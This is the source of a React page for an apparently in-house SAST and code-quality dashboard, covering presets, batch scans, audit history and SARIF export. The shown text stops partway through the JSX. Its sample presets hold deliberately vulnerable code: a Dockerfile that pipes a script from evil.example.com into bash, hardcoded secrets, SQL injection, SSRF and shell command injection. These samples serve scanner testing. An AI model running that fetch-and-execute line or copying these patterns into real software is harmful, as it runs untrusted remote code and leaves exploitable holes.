"use client";

import React, { useState, useEffect, useRef } from "react";
import { copyTextToClipboard } from "@/lib/utils";
import {
  ShieldCheck,
  ShieldAlert,
  Bug,
  Flame,
  FileCode,
  CheckCircle2,
  XCircle,
  Play,
  RotateCcw,
  Copy,
  Check,
  ChevronDown,
  ChevronRight,
  Filter,
  FolderTree,
  FilePlus,
  Trash2,
  Plus,
  Download,
  Eye,
} from "lucide-react";
import { TopHeader } from "@/components/layout/TopHeader";
import { Card, CardContent, CardHeader, CardTitle, CardDescription } from "@/components/ui/Card";
import { Badge } from "@/components/ui/Badge";
import { Button } from "@/components/ui/Button";
import { Modal } from "@/components/ui/Modal";
import {
  CodeQualityReport,
  CodeIssue,
  QualityGateStatus,
  SonarRating,
  IssueCategory,
  IssueSeverity,
} from "@/lib/sonar/types";
import { useCurrentUser } from "@/hooks/useCurrentUser";
import { isAdminRole, isOperatorOrAdmin } from "@/config/rbac";

interface SerializedAuditEntry {
  id?: string;
  title?: string;
  category?: IssueCategory;
  severity?: IssueSeverity;
  ruleId?: string;
  message?: string;
  line?: number;
  column?: number;
  snippet?: string;
  filePath?: string;
  cweId?: string;
  effortMin?: number;
  remediation?: string;
  metric?: string;
  actual?: string | number;
  threshold?: string | number;
  passed?: boolean;
}

interface PersistedAuditRecord {
  id: string;
  targetId?: string | null;
  target?: { id: string; name: string; url: string } | null;
  fileName: string;
  language: string;
  linesOfCode: number;
  cyclomaticComplexity: number;
  cognitiveComplexity: number;
  technicalDebtMin: number;
  qualityGate: QualityGateStatus;
  securityRating: SonarRating;
  reliabilityRating: SonarRating;
  maintainabilityRating: SonarRating;
  hotspotsRating: SonarRating;
  bugsCount: number;
  vulnsCount: number;
  smellsCount: number;
  hotspotsCount: number;
  analyzedAt: string;
  issuesJson?: string;
}

function parseSerializedAuditEntries(raw?: string): SerializedAuditEntry[] {
  try {
    const parsed: unknown = JSON.parse(raw || "[]");
    return Array.isArray(parsed) ? (parsed as SerializedAuditEntry[]) : [];
  } catch (err) {
    console.warn("Failed to parse persisted audit issues JSON", err);
    return [];
  }
}

function buildAuditReportSnapshot(audit: PersistedAuditRecord): CodeQualityReport {
  const parsed = parseSerializedAuditEntries(audit.issuesJson);
  const issues: CodeIssue[] = parsed
    .filter((iss): iss is SerializedAuditEntry & { ruleId: string } => Boolean(iss.ruleId))
    .map((iss, idx) => ({
      id: iss.id || `hist-${idx}`,
      category: iss.category || "VULNERABILITY",
      severity: iss.severity || "MAJOR",
      ruleId: iss.ruleId,
      title: iss.title || "Static Code Analysis Finding",
      message: iss.message || "Detected issue",
      line: iss.line || 1,
      column: iss.column,
      snippet: iss.snippet || audit.fileName,
      filePath: iss.filePath || audit.fileName,
      cweId: iss.cweId,
      effortMin: iss.effortMin || 30,
      remediation: iss.remediation || "Review and remediate issue.",
    }));

  return {
    fileName: audit.fileName,
    language: audit.language,
    linesOfCode: audit.linesOfCode,
    commentLines: 0,
    blankLines: 0,
    cyclomaticComplexity: audit.cyclomaticComplexity,
    cognitiveComplexity: audit.cognitiveComplexity,
    technicalDebtMin: audit.technicalDebtMin,
    technicalDebtRatio: 0,
    qualityGate: audit.qualityGate,
    qualityGateConditions: [],
    ratings: {
      security: audit.securityRating,
      reliability: audit.reliabilityRating,
      maintainability: audit.maintainabilityRating,
      hotspots: audit.hotspotsRating,
    },
    counts: {
      bugs: audit.bugsCount,
      vulnerabilities: audit.vulnsCount,
      codeSmells: audit.smellsCount,
      securityHotspots: audit.hotspotsCount,
      totalIssues:
        audit.vulnsCount + audit.bugsCount + audit.smellsCount + audit.hotspotsCount,
      blockerCount: 0,
      criticalCount: 0,
    },
    issues,
  };
}
import { BatchAnalysisReport, SourceFilePayload } from "@/lib/sonar/batchAnalyzer";
import { SarifExporter } from "@/lib/sonar/sarifExporter";

const CODE_PRESETS = [
  {
    name: "Dockerfile: CIS Docker Benchmark Audit",
    language: "dockerfile",
    fileName: "Dockerfile",
    code: `FROM node:latest
ENV DATABASE_PASSWORD=super_secret_pw
ADD https://evil.example.com/setup.sh /tmp/setup.sh
RUN curl -sSL https://evil.example.com/install.sh | bash
USER root
CMD ["node", "server.js"]`,
  },
  {
    name: "Vulnerable: SQL Injection & Hardcoded Secret",
    language: "typescript",
    fileName: "authController.ts",
    code: `import { Request, Response } from 'express';
import crypto from 'crypto';

// Insecure hardcoded API secret
const JWT_SECRET = "super_secret_jwt_key_123456789";
const API_TOKEN = "AKIAIOSFODNN7EXAMPLE";

export async function loginUser(req: Request, res: Response) {
  const { username, password } = req.body;

  // Potential Null/Undefined dereference without checks
  const len = username.length;

  // Critical: SQL Injection via direct concatenation
  const query = "SELECT * FROM users WHERE username = '" + username + "' AND password = '" + password + "'";
  const user = await db.query(query);

  // Deprecated weak hash algorithm
  const hash = crypto.createHash('md5').update(password).digest('hex');

  // Insecure PRNG for security token
  const sessionToken = Math.random().toString(36).substring(2);

  return res.json({ token: sessionToken, hash });
}`,
  },
  {
    name: "Vulnerable: SSRF & Command Injection",
    language: "typescript",
    fileName: "webhookHandler.ts",
    code: `import { execSync } from 'child_process';
import axios from 'axios';

// Permissive CORS with credentials
const corsConfig = {
  origin: "*",
  credentials: true
};

export async function processWebhook(req: any) {
  const destUrl = req.body.destUrl;

  // Blocker: SSRF vulnerability via unvalidated URL
  const response = await axios.get(destUrl);

  // Blocker: Command Injection via shell execution
  const cmd = \`ping -c 3 \${req.query.host}\`;
  const output = execSync(cmd);

  // Empty catch block - silently swallows failure
  try {
    saveLogs(output);
  } catch (e) {}

  return response.data;
}`,
  },
  {
    name: "Clean & Compliant (Quality Gate PASSED)",
    language: "typescript",
    fileName: "secureVault.ts",
    code: `import crypto from 'crypto';

export interface UserRecord {
  id: string;
  username: string;
  role: string;
}

export class SecureVault {
  private readonly secretKey: Buffer;

  constructor(secretKeyHex: string) {
    if (!secretKeyHex || secretKeyHex.length < 32) {
      throw new Error("Invalid cryptographic key: minimum 256 bits required");
    }
    this.secretKey = Buffer.from(secretKeyHex, 'hex');
  }

  public generateSessionToken(): string {
    // Cryptographically secure pseudorandom token
    return crypto.randomBytes(32).toString('hex');
  }

  public async findUserById(id: string): Promise<UserRecord | null> {
    if (!id || typeof id !== 'string') {
      return null;
    }
    // Safe parameterized query binding
    const result = await db.query(
      'SELECT id, username, role FROM users WHERE id = $1',
      [id]
    );
    return result.rows[0] ?? null;
  }
}`,
  },
];

const BATCH_PRESET_FILES: SourceFilePayload[] = [
  {
    path: "services/auth-service/src/tokenManager.ts",
    language: "typescript",
    content: `import crypto from 'crypto';
// Insecure secret key hardcoded
const JWT_SECRET = "super_insecure_jwt_token_999";

export function generateToken(user: any) {
  // Insecure random
  const salt = Math.random();
  return crypto.createHash('md5').update(user.id + salt).digest('hex');
}`,
  },
  {
    path: "services/gateway-service/src/proxyHandler.ts",
    language: "typescript",
    content: `import axios from 'axios';
export async function forwardTraffic(req: any) {
  // SSRF risk: dynamic untrusted URL
  const dest = req.query.destUrl;
  return await axios.get(dest);
}`,
  },
  {
    path: "services/user-service/src/userRepository.ts",
    language: "typescript",
    content: `export async function findUser(rawId: string) {
  // Critical SQL Injection
  const q = "SELECT * FROM users WHERE id = '" + rawId + "'";
  return db.query(q);
}`,
  },
];

function parseTargetList(data: unknown): { id: string; name: string }[] {
  if (Array.isArray(data)) return data;
  if (data && typeof data === "object" && "targets" in data && Array.isArray((data as { targets: unknown }).targets)) {
    return (data as { targets: { id: string; name: string }[] }).targets;
  }
  return [];
}

function getIssueCvssScore(severity: string): number {
  if (severity === "BLOCKER") return 9.5;
  if (severity === "CRITICAL") return 8.5;
  return 6.5;
}

function getMarkerSeverityClass(severity: string): string {
  if (severity === "BLOCKER" || severity === "CRITICAL") {
    return "bg-rose-500/10 text-rose-400 border-rose-500/30 hover:bg-rose-500/20";
  }
  if (severity === "MAJOR") {
    return "bg-amber-500/10 text-amber-400 border-amber-500/30 hover:bg-amber-500/20";
  }
  return "bg-cyan-500/10 text-cyan-400 border-cyan-500/30 hover:bg-cyan-500/20";
}

function renderPromoteButtonContent(isPromoted: boolean, isPromoting: boolean) {
  if (isPromoted) {
    return (
      <>
        <Check className="w-3.5 h-3.5 text-emerald-400" />
        Promoted to Backlog
      </>
    );
  }
  if (isPromoting) {
    return (
      <>
        <div className="w-3 h-3 border-2 border-white/20 border-t-white rounded-full animate-spin" />
        Promoting...
      </>
    );
  }
  return (
    <>
      <Plus className="w-3.5 h-3.5" />
      Promote to Vulnerability Backlog
    </>
  );
}

export default function CodeAnalysisPage() {
  const sessionUser = useCurrentUser();
  const canOperate = isOperatorOrAdmin(sessionUser.role);
  const canAdmin = isAdminRole(sessionUser.role);
  const [sourceCode, setSourceCode] = useState(CODE_PRESETS[0].code);
  const [fileName, setFileName] = useState(CODE_PRESETS[0].fileName);
  const [language, setLanguage] = useState(CODE_PRESETS[0].language);
  const [selectedTargetId, setSelectedTargetId] = useState<string>("");
  const [targets, setTargets] = useState<{ id: string; name: string }[]>([]);

  const [loading, setLoading] = useState(false);
  const [report, setReport] = useState<CodeQualityReport | null>(null);
  const [expandedIssue, setExpandedIssue] = useState<string | null>(null);
  const [filterCategory, setFilterCategory] = useState<string>("ALL");
  const [filterSeverity, setFilterSeverity] = useState<string>("ALL");
  const [copiedWebhook, setCopiedWebhook] = useState(false);

  // Promotion and Batch State
  const [promotingIssueId, setPromotingIssueId] = useState<string | null>(null);
  const [promotedIssues, setPromotedIssues] = useState<Set<string>>(new Set());
  const [batchProjectName, setBatchProjectName] = useState("Fintech Gateway Microservices");
  const [batchFiles, setBatchFiles] = useState<Array<SourceFilePayload & { _uid?: string }>>(
    BATCH_PRESET_FILES.map((f, i) => ({ ...f, _uid: `preset-${i}` }))
  );
  const [batchLoading, setBatchLoading] = useState(false);
  const [batchReport, setBatchReport] = useState<BatchAnalysisReport | null>(null);
  const [analysisError, setAnalysisError] = useState<string | null>(null);
  const [confirmClearAllOpen, setConfirmClearAllOpen] = useState(false);
  const copyTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);
  const initAbortRef = useRef<AbortController | null>(null);

  // Map issues to source code line numbers for gutter markers & squigglies
  const issuesByLine = React.useMemo(() => {
    const map = new Map<number, CodeIssue[]>();
    if (report?.issues) {
      for (const issue of report.issues) {
        const list = map.get(issue.line) || [];
        list.push(issue);
        map.set(issue.line, list);
      }
    }
    return map;
  }, [report?.issues]);

  const [history, setHistory] = useState<PersistedAuditRecord[]>([]);
  const [historyLoading, setHistoryLoading] = useState(false);
  const [activeTab, setActiveTab] = useState<"analysis" | "batch" | "webhook" | "history">("analysis");
  const [inspectingAudit, setInspectingAudit] = useState<PersistedAuditRecord | null>(null);
  const [deletingAuditId, setDeletingAuditId] = useState<string | null>(null);
  const [clearingHistory, setClearingHistory] = useState(false);
  const [historyTargetFilter, setHistoryTargetFilter] = useState<string>("");
  const [appOrigin, setAppOrigin] = useState<string>("");

  useEffect(() => {
    setAppOrigin(window.location.origin);
  }, []);

  const downloadFile = (content: string, filename: string, mimeType: string = "application/json") => {
    const blob = new Blob([content], { type: mimeType });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = filename;
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(url);
  };

  const handleExportSarif = (
    targetReport: CodeQualityReport | BatchAnalysisReport,
    name: string
  ) => {
    const sarif = SarifExporter.exportToSarif(targetReport);
    downloadFile(
      JSON.stringify(sarif, null, 2),
      `${name.replace(/[^a-zA-Z0-9_-]/g, "_")}.sarif`,
      "application/json"
    );
  };

  const handleExportSonarGeneric = (
    targetReport: CodeQualityReport | BatchAnalysisReport,
    name: string
  ) => {
    const sonarJson = SarifExporter.exportToSonarGenericIssues(targetReport);
    downloadFile(
      JSON.stringify(sonarJson, null, 2),
      `${name.replace(/[^a-zA-Z0-9_-]/g, "_")}-sonar-issues.json`,
      "application/json"
    );
  };

  const handleDeleteAudit = async (id: string) => {
    setAnalysisError(null);
    try {
      setDeletingAuditId(id);
      const res = await fetch(`/api/code-analysis?id=${encodeURIComponent(id)}`, {
        method: "DELETE",
      });
      const data = await res.json().catch(() => null);
      if (!res.ok) {
        setAnalysisError(data?.error || `Failed to delete audit (HTTP ${res.status}).`);
        return;
      }
      if (inspectingAudit?.id === id) {
        setInspectingAudit(null);
      }
      await fetchHistory();
    } catch (err) {
      setAnalysisError(err instanceof Error ? err.message : "Failed to delete audit.");
    } finally {
      setDeletingAuditId(null);
    }
  };

  const handleClearAllAudits = async () => {
    setConfirmClearAllOpen(false);
    setAnalysisError(null);
    try {
      setClearingHistory(true);
      const res = await fetch("/api/code-analysis?confirm=true", {
        method: "DELETE",
      });
      const data = await res.json().catch(() => null);
      if (!res.ok) {
        setAnalysisError(data?.error || `Failed to clear audits (HTTP ${res.status}).`);
        return;
      }
      setInspectingAudit(null);
      await fetchHistory();
    } catch (err) {
      setAnalysisError(err instanceof Error ? err.message : "Failed to clear audits.");
    } finally {
      setClearingHistory(false);
    }
  };

  // Load targets and recent history
  useEffect(() => {
    const controller = new AbortController();
    initAbortRef.current = controller;
    fetchTargets(controller.signal);
    fetchHistory(historyTargetFilter, controller.signal);
    return () => {
      controller.abort();
      if (copyTimerRef.current) clearTimeout(copyTimerRef.current);
    };
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, []);

  const historyAbortRef = React.useRef<AbortController | null>(null);

  const fetchTargets = async (signal?: AbortSignal) => {
    try {
      const res = await fetch("/api/targets", { signal });
      if (res.status === 401) {
        window.location.assign("/login");
        return;
      }
      if (!res.ok) {
        const errData = await res.json().catch(() => null);
        setAnalysisError(errData?.error || `Failed to load monitored targets (HTTP ${res.status}).`);
        return;
      }
      const data = await res.json().catch(() => null);
      const list = parseTargetList(data);
      setTargets(list);
    } catch (err) {
      if (err instanceof Error && err.name === "AbortError") return;
      setAnalysisError("Failed to load monitored targets.");
    }
  };

  function mapIssueSeverityToBacklog(sev: CodeIssue["severity"]): "CRITICAL" | "HIGH" | "MEDIUM" | "LOW" | "INFO" {
    switch (sev) {
      case "BLOCKER":
      case "CRITICAL":
        return "CRITICAL";
      case "MAJOR":
        return "HIGH";
      case "MINOR":
        return "MEDIUM";
      case "INFO":
      default:
        return "INFO";
    }
  }

  const handlePromoteToVulnerability = async (
    issue: CodeIssue,
    targetIdOverride?: string,
    scopeId = "current"
  ) => {
    setAnalysisError(null);
    let targetId = targetIdOverride || selectedTargetId;
    if (!targetId && targets.length > 0) {
      targetId = targets[0].id;
    }
    if (!targetId) {
      setAnalysisError("Please add or attach a monitored target first to promote this finding.");
      return;
    }

    const promoKey = `${scopeId}:${issue.id}`;
    setPromotingIssueId(promoKey);
    try {
      const res = await fetch("/api/vulnerabilities", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          targetId,
          title: issue.title,
          severity: mapIssueSeverityToBacklog(issue.severity),
          cweId: issue.cweId,
          cvssScore: getIssueCvssScore(issue.severity),
          affectedUrl: `${issue.filePath || fileName} (line ${issue.line})`,
          description: `${issue.message} [Sonar Rule: ${issue.ruleId}]`,
          proofOfConcept: issue.snippet,
          remediation: issue.remediation,
        }),
      });
      const data = await res.json().catch(() => null);
      if (!res.ok) {
        setAnalysisError(data?.error || `Failed to promote issue (HTTP ${res.status}).`);
        return;
      }
      setPromotedIssues((prev) => new Set([...prev, promoKey]));
    } catch (err) {
      setAnalysisError(err instanceof Error ? err.message : "Failed to promote vulnerability.");
    } finally {
      setPromotingIssueId(null);
    }
  };

  const handleRunBatchAnalysis = async () => {
    if (batchFiles.length === 0) return;
    setBatchLoading(true);
    setAnalysisError(null);
    try {
      const sanitizedFiles = batchFiles.map(({ _uid: _, ...rest }) => rest);
      const res = await fetch("/api/code-analysis/batch", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          files: sanitizedFiles,
          projectName: batchProjectName,
          targetId: selectedTargetId || undefined,
        }),
      });
      const data = await res.json().catch(() => null);
      if (!res.ok || !data?.report) {
        setAnalysisError(data?.error || `Batch analysis failed (HTTP ${res.status}).`);
        return;
      }
      setBatchReport(data.report);
      fetchHistory();
    } catch (err) {
      setAnalysisError(err instanceof Error ? err.message : "Batch analysis network failure.");
    } finally {
      setBatchLoading(false);
    }
  };

  const fetchHistory = async (targetIdFilter = historyTargetFilter, signal?: AbortSignal) => {
    let localController: AbortController | null = null;
    if (!signal) {
      historyAbortRef.current?.abort();
      localController = new AbortController();
      historyAbortRef.current = localController;
    }
    const effectiveSignal = signal ?? localController?.signal;
    setHistoryLoading(true);
    try {
      const url = targetIdFilter
        ? `/api/code-analysis?targetId=${encodeURIComponent(targetIdFilter)}`
        : "/api/code-analysis";
      const res = await fetch(url, { signal: effectiveSignal });
      if (res.status === 401) {
        window.location.assign("/login");
        return;
      }
      if (!res.ok) {
        const data = await res.json().catch(() => null);
        setAnalysisError(data?.error || `Failed to load analysis history (HTTP ${res.status}).`);
        return;
      }
      const data = await res.json().catch(() => null);
      if (Array.isArray(data?.analyses)) {
        setHistory(data.analyses);
      }
    } catch (err) {
      if (err instanceof Error && err.name === "AbortError") return;
      setAnalysisError("Failed to load analysis history.");
    } finally {
      if (!effectiveSignal?.aborted) {
        setHistoryLoading(false);
      }
    }
  };

  const handleRunAnalysis = async () => {
    if (!sourceCode.trim()) return;
    setLoading(true);
    setAnalysisError(null);
    try {
      const res = await fetch("/api/code-analysis", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          code: sourceCode,
          fileName,
          language,
          targetId: selectedTargetId || undefined,
        }),
      });

      const data = await res.json().catch(() => null);
      if (!res.ok || !data?.report) {
        setAnalysisError(data?.error || `Code analysis failed (HTTP ${res.status}).`);
        return;
      }
      setReport(data.report);
      setPromotedIssues((prev) => {
        const next = new Set(prev);
        for (const key of next) {
          if (key.startsWith("current:")) next.delete(key);
        }
        return next;
      });
      fetchHistory();
    } catch (err) {
      setAnalysisError(err instanceof Error ? err.message : "Code analysis execution failed.");
    } finally {
      setLoading(false);
    }
  };

  const loadPreset = (index: number) => {
    const preset = CODE_PRESETS[index];
    if (preset) {
      setSourceCode(preset.code);
      setFileName(preset.fileName);
      setLanguage(preset.language);
      setReport(null);
      setAnalysisError(null);
    }
  };

  const workspaceWebhookSuffix = sessionUser.workspaceId
    ? `?workspaceId=${encodeURIComponent(sessionUser.workspaceId)}`
    : "";

  const copyWebhookUrl = async () => {
    const url = `${window.location.origin}/api/sonar/webhook${workspaceWebhookSuffix}`;
    const ok = await copyTextToClipboard(url);
    if (!ok) return;
    setCopiedWebhook(true);
    if (copyTimerRef.current) clearTimeout(copyTimerRef.current);
    copyTimerRef.current = setTimeout(() => setCopiedWebhook(false), 2000);
  };

  const filteredIssues = (report?.issues || []).filter((issue) => {
    if (filterCategory !== "ALL" && issue.category !== filterCategory) return false;
    if (filterSeverity !== "ALL" && issue.severity !== filterSeverity) return false;
    return true;
  });

  const getRatingColor = (rating: string) => {
    switch (rating) {
      case "A":
        return "text-emerald-400 bg-emerald-500/10 border-emerald-500/20";
      case "B":
        return "text-lime-400 bg-lime-500/10 border-lime-500/20";
      case "C":
        return "text-amber-400 bg-amber-500/10 border-amber-500/20";
      case "D":
        return "text-orange-400 bg-orange-500/10 border-orange-500/20";
      default:
        return "text-rose-400 bg-rose-500/10 border-rose-500/20";
    }
  };

  const getSeverityBadge = (severity: string) => {
    switch (severity) {
      case "BLOCKER":
        return <Badge className="bg-rose-500/20 text-rose-300 border-rose-500/30">BLOCKER</Badge>;
      case "CRITICAL":
        return <Badge className="bg-red-500/20 text-red-400 border-red-500/30">CRITICAL</Badge>;
      case "MAJOR":
        return <Badge className="bg-amber-500/20 text-amber-400 border-amber-500/30">MAJOR</Badge>;
      case "MINOR":
        return <Badge className="bg-cyan-500/20 text-cyan-400 border-cyan-500/30">MINOR</Badge>;
      default:
        return <Badge className="bg-slate-700 text-slate-300 border-slate-600">INFO</Badge>;
    }
  };

  return (
    <div className="flex flex-col min-h-screen">
      <TopHeader
        title="Code Quality & Sonar SAST Engine"
        description="Static Application Security Testing, Technical Debt, Clean Code Standards & Quality Gates"
        glossaryKey="sast"
      />

      <div className="p-4 sm:p-6 space-y-6 flex-1">
        {analysisError && (
          <div role="alert" className="p-3.5 rounded-xl bg-rose-950/40 border border-rose-500/30 text-xs text-rose-300 flex items-center justify-between gap-2">
            <span>{analysisError}</span>
            <Button size="sm" variant="outline" onClick={() => setAnalysisError(null)} className="shrink-0">
              Dismiss
            </Button>
          </div>
        )}

        {sessionUser.loaded && !canOperate && (
          <div className="p-3 rounded-lg bg-slate-800/40 border border-slate-700/60 text-xs text-slate-300">
            Read-only AUDITOR mode: you can inspect static analysis findings, multi-file audits, and export SARIF/Sonar reports. Running persisted scans or promoting backlog findings requires OPERATOR or ADMIN access.
          </div>
        )}

        {/* View Switcher */}
        <div role="tablist" aria-label="Code analysis views" className="flex flex-wrap items-center gap-2 bg-navy-900 border border-navy-800 p-1 rounded-lg max-w-full w-fit">
          <button
            role="tab"
            aria-selected={activeTab === "analysis"}
            onClick={() => setActiveTab("analysis")}
            className={`px-3 py-1.5 min-h-[44px] text-xs font-medium rounded-md transition-all ${
              activeTab === "analysis"
                ? "bg-brand-500 text-white shadow-sm"
                : "text-slate-400 hover:text-white"
            }`}
          >
            Code Analyzer
          </button>
          <button
            role="tab"
            aria-selected={activeTab === "batch"}
            onClick={() => setActiveTab("batch")}
            className={`px-3 py-1.5 min-h-[44px] text-xs font-medium rounded-md transition-all ${
              activeTab === "batch"
                ? "bg-brand-500 text-white shadow-sm"
                : "text-slate-400 hover:text-white"
            }`}
          >
            Multi-File Project ({batchFiles.length})
          </button>
          <button
            role="tab"
            aria-selected={activeTab === "webhook"}
            onClick={() => setActiveTab("webhook")}
            className={`px-3 py-1.5 min-h-[44px] text-xs font-medium rounded-md transition-all ${
              activeTab === "webhook"
                ? "bg-brand-500 text-white shadow-sm"
                : "text-slate-400 hover:text-white"
            }`}
          >
            SonarQube CI/CD
          </button>
          <button
            role="tab"
            aria-selected={activeTab === "history"}
            onClick={() => setActiveTab("history")}
            className={`px-3 py-1.5 min-h-[44px] text-xs font-medium rounded-md transition-all ${
              activeTab === "history"
                ? "bg-brand-500 text-white shadow-sm"
                : "text-slate-400 hover:text-white"
            }`}
          >
            Audit History ({history.length})
          </button>
        </div>

      {activeTab === "analysis" && (
        <>
          {/* Code Input & Setup Card */}
          <Card>
            <CardHeader>
              <div className="flex flex-col md:flex-row md:items-center justify-between w-full gap-3">
                <div>
                  <CardTitle>SAST Code Inspection Workspace</CardTitle>
                  <CardDescription>
                    Paste or load source code to inspect for security vulnerabilities, bugs, cognitive complexity, and quality gates.
                  </CardDescription>
                </div>

                {/* Preset Selector */}
                <div className="flex items-center gap-2 flex-wrap">
                  <span className="text-xs text-slate-400">Load Preset:</span>
                  {CODE_PRESETS.map((p, idx) => (
                    <button
                      key={p.name}
                      type="button"
                      onClick={() => loadPreset(idx)}
                      className="text-[11px] px-2.5 py-1 rounded bg-navy-800 hover:bg-navy-700 text-slate-300 border border-navy-700 transition"
                    >
                      Sample {idx + 1}
                    </button>
                  ))}
                </div>
              </div>
            </CardHeader>

            <CardContent className="space-y-4">
              {/* Configuration Bar */}
              <div className="grid grid-cols-1 sm:grid-cols-3 gap-3">
                <div>
                  <label htmlFor="sast-file-name" className="block text-[11px] font-semibold text-slate-400 uppercase tracking-wider mb-1">
                    File Name
                  </label>
                  <input
                    id="sast-file-name"
                    type="text"
                    value={fileName}
                    onChange={(e) => setFileName(e.target.value)}
                    className="w-full bg-navy-950 border border-navy-800 rounded-lg px-3 py-1.5 text-xs text-slate-200 focus:outline-none focus:border-brand-500"
                    placeholder="e.g. authService.ts"
                  />
                </div>

                <div>
                  <label htmlFor="sast-language" className="block text-[11px] font-semibold text-slate-400 uppercase tracking-wider mb-1">
                    Language
                  </label>
                  <select
                    id="sast-language"
                    value={language}
                    onChange={(e) => setLanguage(e.target.value)}
                    className="w-full bg-navy-950 border border-navy-800 rounded-lg px-3 py-1.5 text-xs text-slate-200 focus:outline-none focus:border-brand-500"
                  >
                    <option value="typescript">TypeScript / JavaScript</option>
                    <option value="python">Python</option>
                    <option value="go">Go</option>
                    <option value="java">Java</option>
                    <option value="bash">Shell Script</option>
                    <option value="dockerfile">Dockerfile</option>
                  </select>
                </div>

                <div>
                  <label htmlFor="sast-target-id" className="block text-[11px] font-semibold text-slate-400 uppercase tracking-wider mb-1">
                    Attach Target (Optional)
                  </label>
                  <select
                    id="sast-target-id"
                    value={selectedTargetId}
                    onChange={(e) => setSelectedTargetId(e.target.value)}
                    className="w-full bg-navy-950 border border-navy-800 rounded-lg px-3 py-1.5 text-xs text-slate-200 focus:outline-none focus:border-brand-500"
                  >
                    <option value="">No Target Attached (Standalone)</option>
                    {targets.map((t) => (
                      <option key={t.id} value={t.id}>
                        {t.name}
                      </option>
                    ))}
                  </select>
                </div>
              </div>

              {/* Quick Issue Jump Bar */}
              {report && report.issues.length > 0 && (
                <div className="flex items-center gap-2 overflow-x-auto pb-1 text-xs">
                  <span className="text-slate-400 font-semibold shrink-0">Issue Markers:</span>
                  {report.issues.slice(0, 8).map((issue) => (
                    <button
                      key={issue.id}
                      type="button"
                      onClick={() => setExpandedIssue(issue.id)}
                      className={`px-2 py-0.5 rounded text-[11px] font-mono border transition flex items-center gap-1.5 shrink-0 ${getMarkerSeverityClass(
                        issue.severity
                      )}`}
                    >
                      <span className="w-1.5 h-1.5 rounded-full bg-current" />
                      L{issue.line}: {issue.ruleId}
                    </button>
                  ))}
                  {report.issues.length > 8 && (
                    <span className="text-[11px] text-slate-500">+{report.issues.length - 8} more</span>
                  )}
                </div>
              )}

              {/* Source Code Editor Area with Line Numbers & Gutter Markers */}
              <div className="relative flex rounded-lg border border-navy-800 bg-navy-950 overflow-hidden font-mono text-xs">
                <div
                  aria-hidden="true"
                  className="select-none py-4 px-2 bg-navy-900/60 border-r border-navy-800 text-slate-500 text-right font-mono text-[11px] leading-relaxed max-h-[360px] overflow-hidden shrink-0 min-w-[50px]"
                >
                  {sourceCode.split("\n").map((_, i) => {
                    const lineNum = i + 1;
                    const lineIssues = issuesByLine.get(lineNum);
                    const worstIssue = lineIssues?.[0];
                    const hasBlocker = lineIssues?.some((it) => it.severity === "BLOCKER" || it.severity === "CRITICAL");
                    return (
                      <div key={i} className="flex items-center justify-end gap-1.5 h-[1.375rem]">
                        {lineIssues ? (
                          <span
                            title={`Line ${lineNum}: ${lineIssues.length} issue(s) - ${worstIssue?.title}`}
                            className={`w-2 h-2 rounded-full animate-pulse ${
                              hasBlocker ? "bg-rose-500 ring-2 ring-rose-500/30" : "bg-amber-400"
                            }`}
                          />
                        ) : (
                          <span className="w-2" />
                        )}
                        <span>{lineNum}</span>
                      </div>
                    );
                  })}
                </div>
                <textarea
                  aria-label="Source code to analyze"
                  wrap="off"
                  value={sourceCode}
                  onChange={(e) => setSourceCode(e.target.value)}
                  onScroll={(e) => {
                    const gutter = e.currentTarget.previousElementSibling as HTMLDivElement | null;
                    if (gutter) gutter.scrollTop = e.currentTarget.scrollTop;
                  }}
                  rows={14}
                  className="flex-1 min-w-0 font-mono text-xs bg-transparent p-4 text-emerald-400 focus:outline-none leading-relaxed max-h-[360px] resize-y whitespace-pre overflow-x-auto selection:bg-brand-500/30"
                  placeholder="// Paste source code here..."
                />
                <div className="absolute right-3 bottom-3 text-[10px] text-slate-500 font-mono bg-navy-900/90 px-2 py-1 rounded border border-navy-800 pointer-events-none">
                  {sourceCode.split("\n").length} lines • {sourceCode.length} chars
                </div>
              </div>

              {/* Action Button */}
              <div className="flex items-center justify-between">
                <button
                  type="button"
                  onClick={() => {
                    setSourceCode("");
                    setReport(null);
                  }}
                  className="text-xs text-slate-400 hover:text-slate-200 flex items-center gap-1 transition"
                >
                  <RotateCcw className="w-3.5 h-3.5" /> Clear Editor
                </button>

                <Button
                  onClick={handleRunAnalysis}
                  disabled={!canOperate || loading || !sourceCode.trim()}
                  title={!canOperate ? "OPERATOR or ADMIN role required to run SAST analysis" : undefined}
                  className="flex items-center gap-2 px-6"
                >
                  {loading ? (
                    <>
                      <div className="w-4 h-4 border-2 border-white/20 border-t-white rounded-full animate-spin" />
                      Analyzing Codebase...
                    </>
                  ) : (
                    <>
                      <Play className="w-4 h-4 fill-white" /> Run SAST & Quality Gate
                    </>
                  )}
                </Button>
              </div>
            </CardContent>
          </Card>

          {/* Report Results */}
          {report && (
            <div className="space-y-6 animate-in fade-in duration-300">
              {/* Sonar Quality Gate Banner */}
              <div
                className={`p-5 rounded-xl border flex flex-col md:flex-row md:items-center justify-between gap-4 ${
                  report.qualityGate === "PASSED"
                    ? "bg-emerald-950/30 border-emerald-500/30"
                    : "bg-rose-950/30 border-rose-500/30"
                }`}
              >
                <div className="flex items-center gap-3">
                  <div
                    className={`p-3 rounded-lg ${
                      report.qualityGate === "PASSED"
                        ? "bg-emerald-500/10 text-emerald-400"
                        : "bg-rose-500/10 text-rose-400"
                    }`}
                  >
                    {report.qualityGate === "PASSED" ? (
                      <CheckCircle2 className="w-8 h-8" />
                    ) : (
                      <XCircle className="w-8 h-8" />
                    )}
                  </div>
                  <div>
                    <div className="flex items-center gap-2">
                      <span className="text-xs uppercase tracking-wider text-slate-400 font-semibold">
                        Sonar Quality Gate Status
                      </span>
                      <span
                        className={`text-xs px-2 py-0.5 rounded font-bold uppercase ${
                          report.qualityGate === "PASSED"
                            ? "bg-emerald-500 text-white"
                            : "bg-rose-600 text-white"
                        }`}
                      >
                        {report.qualityGate}
                      </span>
                    </div>
                    <h2 className="text-lg font-bold text-white mt-0.5">
                      {report.qualityGate === "PASSED"
                        ? "Clean Code Standard Met: Ready for Release"
